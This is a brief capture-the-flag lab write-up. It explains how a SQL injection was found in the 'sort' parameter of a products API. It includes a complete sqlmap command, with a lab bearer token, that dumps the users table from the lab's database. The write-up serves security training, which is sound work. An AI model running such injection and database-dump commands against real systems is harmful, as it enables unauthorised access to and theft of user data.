
Daily challenge.
Hint: *Inject all the things.*

The lab purpose is to try to inject every entry point possible and find the correct one, which is vulnerable to SQLi and through this to dump the flag from database.

The vulnerable endpoint is `/api/products?search=test` which is accessible in the UI in the search feature.
I discovered that I can change parameter from `?search` to `?sort`, and sort items depending on price.
The sqlmap command I used to dump the users table from the database:

`sqlmap -u "https://lab-1793286832981-cvt31x.labs-app.bugforge.io/api/products?sort=price*" --batch --dump --level=3 --headers="Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6NSwidXNlcm5hbWUiOiJoYWNrZXIiLCJpYXQiOjE3OTMyODc2MTd9.pammUZkvDr49hotdzg19Tb7uEwjYMCKb4_dYIea6_k0" --threads=10 -T users`

![](Images/cafeclub-010.png)